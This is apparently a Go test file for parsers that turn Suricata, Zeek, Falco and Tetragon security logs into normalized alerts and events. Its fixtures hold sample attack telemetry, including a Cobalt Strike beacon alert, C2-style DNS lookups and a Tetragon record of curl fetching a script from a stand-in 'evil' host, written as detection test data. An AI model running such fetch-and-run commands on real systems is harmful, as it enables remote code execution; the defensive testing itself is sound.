package external

import "testing"

func TestParseSuricataEVE(t *testing.T) {
	payload := []byte(`{"timestamp":"2026-01-01T12:00:00Z","event_type":"alert","src_ip":"10.0.0.10","src_port":54321,"dest_ip":"203.0.113.5","dest_port":4444,"proto":"TCP","alert":{"signature":"ET MALWARE Cobalt Strike Beacon","signature_id":2024001,"category":"A Network Trojan was detected","severity":1}}
{"timestamp":"2026-01-01T12:00:01Z","event_type":"dns","src_ip":"10.0.0.10","src_port":53000,"dest_ip":"8.8.8.8","dest_port":53,"proto":"UDP","dns":{"rrname":"evil.example.com."}}`)

	res, err := ParseSuricataEVE(payload, "ids-1")
	if err != nil {
		t.Fatal(err)
	}
	if res.Parsed != 2 || len(res.Events) != 2 || len(res.Alerts) != 1 {
		t.Fatalf("unexpected Suricata result: parsed=%d events=%d alerts=%d", res.Parsed, len(res.Events), len(res.Alerts))
	}
	if res.Alerts[0].Severity != "critical" || res.Alerts[0].RuleID != "suricata/2024001" {
		t.Fatalf("unexpected alert: %+v", res.Alerts[0])
	}
	if res.Events[1].GetNetwork().Protocol != "dns" || res.Events[1].GetNetwork().RemoteAddress != "evil.example.com" {
		t.Fatalf("unexpected dns event: %+v", res.Events[1].GetNetwork())
	}
}

func TestParseZeekJSON(t *testing.T) {
	payload := []byte(`{"ts":1767268800,"uid":"C123","id.orig_h":"10.0.0.5","id.orig_p":50000,"id.resp_h":"8.8.8.8","id.resp_p":53,"proto":"udp","query":"c2.trycloudflare.com."}
{"ts":1767268801,"uid":"C124","id.orig_h":"10.0.0.5","id.resp_h":"198.51.100.2","id.resp_p":443,"note":"SSL::Invalid_Server_Cert","msg":"Self-signed cert"}`)

	res, err := ParseZeekJSON(payload, "", "zeek-1")
	if err != nil {
		t.Fatal(err)
	}
	if res.Parsed != 2 || len(res.Events) != 1 || len(res.Alerts) != 1 {
		t.Fatalf("unexpected Zeek result: parsed=%d events=%d alerts=%d", res.Parsed, len(res.Events), len(res.Alerts))
	}
	if res.Events[0].GetNetwork().RemoteAddress != "c2.trycloudflare.com" {
		t.Fatalf("unexpected Zeek DNS event: %+v", res.Events[0].GetNetwork())
	}
}

func TestParseFalcoAndTetragonJSON(t *testing.T) {
	falco := []byte(`{"uuid":"f-1","output":"Shell spawned in container","priority":"Critical","rule":"Terminal shell in container","time":"2026-01-01T12:00:00Z","output_fields":{"k8s.ns.name":"prod","proc.name":"sh"}}`)
	fRes, err := ParseFalcoJSON(falco, "k8s-node")
	if err != nil {
		t.Fatal(err)
	}
	if len(fRes.Alerts) != 1 || fRes.Alerts[0].Severity != "critical" || fRes.Alerts[0].Engine != "falco" {
		t.Fatalf("unexpected Falco result: %+v", fRes)
	}

	tetragon := []byte(`{"node_name":"worker-1","time":"2026-01-01T12:00:00Z","process_exec":{"process":{"pid":42,"binary":"/usr/bin/curl","arguments":"http://evil/sh","pod":{"namespace":"default","name":"web-1"}},"parent":{"pid":1,"binary":"/bin/sh"}}}
{"node_name":"worker-1","time":"2026-01-01T12:00:01Z","process_kprobe":{"process":{"pid":42,"binary":"/usr/bin/curl"},"function_name":"sys_execve","action":"KPROBE_ACTION_SIGKILL"}}`)
	tRes, err := ParseTetragonJSON(tetragon, "worker-1")
	if err != nil {
		t.Fatal(err)
	}
	if len(tRes.Events) != 1 || len(tRes.Alerts) != 1 || tRes.Alerts[0].Severity != "critical" {
		t.Fatalf("unexpected Tetragon result: events=%d alerts=%d", len(tRes.Events), len(tRes.Alerts))
	}
	if tRes.Events[0].GetProcess().User != "k8s:default/web-1" {
		t.Fatalf("expected k8s pod attribution, got %q", tRes.Events[0].GetProcess().User)
	}
}
